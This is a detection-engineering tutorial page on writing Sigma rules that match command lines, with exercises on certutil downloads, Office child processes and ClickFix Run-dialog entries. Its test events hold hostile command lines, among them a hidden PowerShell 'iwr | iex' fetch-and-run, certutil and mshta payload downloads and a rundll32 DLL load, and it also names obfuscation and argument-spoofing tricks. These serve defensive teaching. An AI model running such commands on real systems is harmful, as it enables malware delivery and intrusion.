---
icon: rule
title: Command-line matching
description: Match command lines by the tokens a program reads, and know when argument order, quoting, spacing, path forms or truncation will break a fixed string.
---

Suppose a threat report includes the command someone used to download a file. Searching for that line in your SIEM is a good way to find another copy of the same command, but you may also want to know whether anyone else used the program to download a file.

The difficulty is that your query searches the text in the log, while the program interprets that text as a set of arguments. Changes that make little difference to the program can leave your search with nothing to match. We'll use the download to work out which parts of the command matter, then check how much of that evidence reaches the SIEM.

<Cards>
<Card href="/docs/deeper/windash">A slash or a Unicode dash in place of the hyphen.</Card>
<Card href="/docs/deeper/encoded">Encoded text at each of its three offsets.</Card>
<Card href="/docs/deeper/obfuscation">Program names escaped with carets and quotes.</Card>
</Cards>

## A fixed phrase

The first rule uses a phrase from the reported `certutil` command. As you compare it with the test events, notice how much of the line has to appear in the same order for the rule to match.

```sigma live focus="9-10"
title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: '-urlcache -split -f http'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker copies the report's certutil command to fetch a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": false, "_note": "An administrator clears the certutil URL cache", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache * delete"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

All three events grade as expected, yet one small edit to the first event's `CommandLine` can turn it to **Missed**.

> [!TASK] Break the match
> Try each change on the first event, one at a time. Move `-f` before `-urlcache`. Put two spaces after `-urlcache`. Drop `-split`, which only controls how certutil writes the file. Write `https` and leave the rest alone, and notice that this one still matches. Each of the others still downloads the file.

The command still downloads the file in each case. That's because `certutil` accepts the options in any order and ignores repeated whitespace. By copying the phrase into the rule, you've made the order, spacing and even an optional flag part of the evidence you require.

## Matching tokens

You can give the options the same freedom they have in the program by looking for each required piece of text separately. These pieces are often called tokens. In the revised rule, `windash` adds the `/urlcache` spelling and a separate selection for the URL scheme picks up `https` and quoted URLs. Try the same edits again.

```sigma live focus="9-15"
title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith: '\certutil.exe'
  selection_flag:
    CommandLine|windash|contains: '-urlcache'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker copies the report's certutil command to fetch a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "The same download with the options reordered and -split dropped", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -f -urlcache https://198.51.100.20/update.dat update.dat"},
  {"_expect": true, "_note": "A download with slash switches, double spaces and a quoted URL", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "\"C:\\Windows\\System32\\certutil.exe\" /urlcache  /f  \"http://203.0.113.7/a.txt\" a.txt"},
  {"_expect": false, "_note": "An administrator clears the certutil URL cache", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache * delete"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

The revised rule can find the tokens in any order, with different spacing and without the optional flag. There's a cost to that flexibility. The query searches the whole line, so the text it finds might belong to different arguments. Other ways to download a file, such as using `-verifyctl` or calling `bitsadmin`, also fall outside this example.

For a broader set of download verbs, look at SigmaHQ's [Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml). It adds `OriginalFileName` for renamed copies and ends each verb with a space so `urlcache ` can't match inside a longer word.

| Variation | Example | Survives it |
| --- | --- | --- |
| Argument order | `-f -urlcache` | One value per token, joined with `all of` or `contains\|all` |
| Repeated or tab whitespace | `-urlcache  -f` | Tokens without spaces in them |
| Optional flags | `-split` dropped | Leave optional flags out of the rule |
| Quoting | `"http://..."`, `"C:\...\certutil.exe"` | Tokens that stop short of the quote |
| Switch character | `/urlcache`, `–urlcache` | `windash`, see [Windash switches](/docs/deeper/windash) |
| Abbreviated parameters | PowerShell `-e`, `-enc`, `-EncodedCommand` | A regex anchored on a space or a list of prefixes |
| Escapes | `c^e^r^t^u^t^i^l` | See [Carets and quotes](/docs/deeper/obfuscation) |

`powershell.exe` accepts prefixes of a parameter name, so `-EncodedCommand` also runs as `-e`, `-enc` or `-encod`, and `contains: '-enc'` misses the shortest form. SigmaHQ's [Suspicious Encoded PowerShell Command Line](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd.yml) matches `' -e'` to cover every prefix and requires Base64 content as well, so `-ExecutionPolicy` alone doesn't fire it.

## Matching values

Once you've chosen the text you want to find, decide how much of the field it should occupy. By default Sigma compares the whole field with the value you supply, ignoring case. A modifier after `|` changes that comparison. Look at how the same field is tested in the examples below.

| Modifier | Matches | Example |
|---|---|---|
| `contains` | The value anywhere in the field | `userAgent\|contains: 'kali'` |
| `startswith`, `endswith` | The value at the start or end | `userIdentity.arn\|endswith: ':root'` |
| `all` | Every value in the list, instead of any one | `requestParameters\|contains\|all: [...]` |
| `re` | A regular expression | `eventName\|re: '^(Get\|List)'` |
| `cidr` | An IPv4 or IPv6 range | `sourceIPAddress\|cidr: 10.0.0.0/8` |
| `exists` | The presence of a field, whatever its value | `errorCode\|exists: true` |

Some backends compare case-sensitively even without `cased`, the modifier for a case-sensitive match, as the [field mapping page](/docs/data-quality/field-mapping) shows. With the Elasticsearch backend 2.3.0, ES|QL output wraps fields in `to_lower` and lowers the values. Lucene compares `keyword` fields as stored, and EQL ignores case. A regex stays case-sensitive in ES|QL unless it carries `|i`. The [full list](https://sigmahq.io/docs/basics/modifiers.html) has a dozen more modifiers.

## A rule that matches nothing

You can see why that distinction matters in a rule for Office starting a script host or LOLBin after a phishing email. The rule below has a severity of `high` and converts without an error. Run it against the two attack events and compare what it asks for with the values the machines recorded.

```sigma live exercise focus="7-15"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage:
      - 'winword.exe'
      - 'excel.exe'
    Image|endswith:
      - '\wscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe C:\\Users\\Public\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

The Word and Excel attacks both show as **Missed**. Before reading on, try to find the bug and fix it in the editor. Compare the `ParentImage` values in the rule with the events, and recall what a field without a modifier means.

## Fixing the modifier

> [!SUCCESS]- Show the answer
> `ParentImage: 'winword.exe'` asks for a whole value equal to `winword.exe`, but events record the full path. Use `|endswith` with a leading backslash, as the `Image` list already does, so `excel.exe` doesn't match `notexcel.exe`.

```sigma live focus="9-11"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\winword.exe'
      - '\excel.exe'
    Image|endswith:
      - '\wscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe C:\\Users\\Public\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

Adopt SigmaHQ's [Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml) instead of this narrow copy. The maintained rule also lists `msdt.exe`, the child Follina used. Sigma values are case-insensitive, so `\winword.exe` matches `WINWORD.EXE`, and the ES|QL output keeps that by wrapping the field in `to_lower`.

## Path forms

The fix relies on one more assumption. The backslash in `endswith: '\winword.exe'` only helps if your sensor records the program as part of a Windows path. Compare the different ways the same file can appear below, bearing in mind that the name in `CommandLine` also depends on how the parent invoked it.

| Form | Example | Where it appears |
| --- | --- | --- |
| Bare name | `certutil` | `CommandLine` when the parent relied on `PATH` |
| Quoted full path | `"C:\Windows\System32\certutil.exe"` | `CommandLine` from Explorer and most launchers |
| Short 8.3 name | `C:\PROGRA~1\Contoso\agent.exe` | `CommandLine`, when the parent passed it |
| Device path | `\Device\HarddiskVolume3\Windows\System32\certutil.exe` | Image fields from some endpoint detection and response (EDR) sensors |
| Redirected folder | `C:\Windows\SysWOW64\`, `C:\Windows\Sysnative\` | 32-bit processes on 64-bit Windows |

Match the program on `Image`, which the sensor resolves, and keep `CommandLine` for the arguments. A rule with `CommandLine|startswith: 'certutil'` misses every quoted and full-path launch. Before you deploy, look at real `Image` values for the sensor in question. `startswith: 'C:\Windows\'` matches nothing on a sensor that writes device paths.

## A rule that matches too much

ClickFix pages trick a user into pasting a command into the Run dialog, and Windows records it under the `RunMRU` key, in entries that Microsoft's [ClickFix analysis](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/) describes. Its [hunting query](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml) notes that entries such as `mshta\1` are benign. This community rule fires on far more than ClickFix.

```sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="9-21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\Explorer\RunMRU\'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: 1 of selection_*
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iwr https://example.net/v.ps1 | iex\" # I am not a robot - ID 2281\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1003\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "https://intranet.contoso.com/\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\SOFTWARE\\Classes\\contoso\\shell\\open\\command\\(Default)", "Details": "\"C:\\Windows\\System32\\cmd.exe\" /c start \"\" \"C:\\Program Files\\Contoso\\app.exe\" \"%1\""}
]
```

Look at the matches you would have to investigate. Typing `cmd` into the Run dialog is enough to trigger the rule, as are an intranet link and an installer that writes outside `RunMRU`. Disabling a noisy rule like this would also cost you the two ClickFix matches.

Before reading on, try to keep both ClickFix matches while excluding the four benign events. Read the condition and decide which selections need to occur together to describe a pasted payload.

## Fixing the condition

> [!SUCCESS]- Show the answer
> `1 of selection_*` lets any selection match alone, when you want all three: a `RunMRU` entry that starts an interpreter and fetches from the web.

```sigma live focus="10,21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\Explorer\RunMRU'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
falsepositives:
  - Users pasting a URL into a command they typed themselves
level: high
```
```json events
[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iwr https://example.net/v.ps1 | iex\" # I am not a robot - ID 2281\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1003\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "https://intranet.contoso.com/\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\SOFTWARE\\Classes\\contoso\\shell\\open\\command\\(Default)", "Details": "\"C:\\Windows\\System32\\cmd.exe\" /c start \"\" \"C:\\Program Files\\Contoso\\app.exe\" \"%1\""}
]
```

> [!WARNING] Trailing backslashes in registry paths
> A trailing backslash after `RunMRU` makes the converted KQL match nothing, so the fix also drops it. Put it back on line 10 and select the KQL target. With pysigma-backend-kusto 1.0.1 and `microsoft_xdr`, the clause becomes `RegistryKey endswith "\\Explorer\\RunMRU*"` with a literal asterisk. The test events still pass because they run against the Sigma rule. SigmaHQ's [ClickFix registry rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml) has the same problem, so read the converted query for every target you deploy.

> [!FIELD] SigmaHQ, 2024
> When a rule matches too much, split it into an alert and a hunt, as SigmaHQ's `RunMRU` rules by Ahmed Farouk and Nasreddine Bencherchali do. The `high` [rule in `rules/`](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_runmru_susp_command_execution.yml) needs PowerShell plus a suspicious keyword, and the `low` [rule in `rules-threat-hunting/`](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/registry/registry_set/registry_set_runmru_command_execution.yml) keeps every entry for hunters.

Short tokens also match inside longer words. `contains: 'cmd'` matches `cmdkey`, `C:\cmdb\` and `-cmd`, and `contains: 'curl'` matches any path with `curl` in it. Where a short token matters, anchor it with a space or a backslash, as in `' cmd '` or `'\cmd.exe'`, or match it with a regex that names the boundary.

## Truncated command lines

Before you spend more time refining a match, check whether the text you need survived collection. Encoded PowerShell commands and inline scripts can be long enough to exceed one of the limits below. A complete command on the host may reach your search as little more than its opening arguments.

| Layer | Limit |
| --- | --- |
| Windows `CreateProcess` | 32,767 characters, so longer payloads move into files or environment variables |
| rsyslog forwarding | 8K messages by default, see [Telemetry requirements](/docs/coverage/telemetry) |
| Elastic Defend `process.command_line.caseless` | Not indexed past 1,024 characters, see the [Elastic guide](/docs/elastic) |
| Splunk `TRUNCATE` in `props.conf` | 10,000 bytes per line by default |

If the recorded value ends before the token you're looking for, a `contains` condition can't find it. Moving that condition to the front of the query changes nothing about the text the SIEM received. The query can still convert and run without an error.

Take a long command from your fleet and compare the original event with the indexed `CommandLine`. Use `len()` or `strlen()` to check how long the stored values get. If they repeatedly stop at the same length, follow the event through the stages above to find where it was cut short.

Where you can, correct the collection limit and test again with a fresh event. If you're working with records that have already been shortened, look for distinctive evidence near the beginning of the recorded command and test how well it distinguishes the activity from routine use.

## Recorded versus interpreted

Even a complete `CommandLine` needs some interpretation. On Windows it records a string supplied at process creation. What the program eventually acts on depends on how the shell and the program handle that string. The examples below show how the evidence changes along the way.

- `cmd.exe` strips carets before starting the child, so they appear only in cmd's own event. Quotes inside an argument reach the child's command line, and the program's own parser drops them, so `-url"cache"` runs as `-urlcache`. [Carets and quotes](/docs/deeper/obfuscation) covers both.
- Environment variables such as `%COMSPEC%` stay unexpanded in the parent's command line and appear expanded in the child's.
- On Linux the shell removes quoting before `execve`, and sensors join `argv` with spaces. `sh -c "curl x | sh"` is recorded as `sh -c curl x | sh`, so the argument boundaries are gone.
- A process can be created suspended with harmless arguments, then have its command line in the process environment block (PEB) rewritten before it resumes. Cobalt Strike's `argue` command does this, and the creation event records the harmless version.
- `RunMRU` stores what the user typed plus a `\1` suffix, so the ClickFix events above end in `\1`.

<CommandLineExplorer />

Where you can, confirm a command line with a second source that records what happened, such as the network connection, the file write or PowerShell script block logging, and see [Behavioural detection](/docs/behaviour) for rules on those outcomes.

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma conditions](https://sigmahq.io/docs/basics/conditions.html)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [SigmaHQ: Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml)
- [Microsoft: Think before you ClickFix](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/)
- [Azure-Sentinel: ClickFix and FileFix execution correlated with RunMRU](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml)
- [SigmaHQ: Potential ClickFix Execution Pattern - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml)
- [Microsoft: CreateProcessW](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw)
- [Wietze Beukema: Windows command-line obfuscation](https://wietze.github.io/blog/windows-command-line-obfuscation)
- [Adam Chester: How to Argue like Cobalt Strike](https://blog.xpnsec.com/how-to-argue-like-cobalt-strike/)
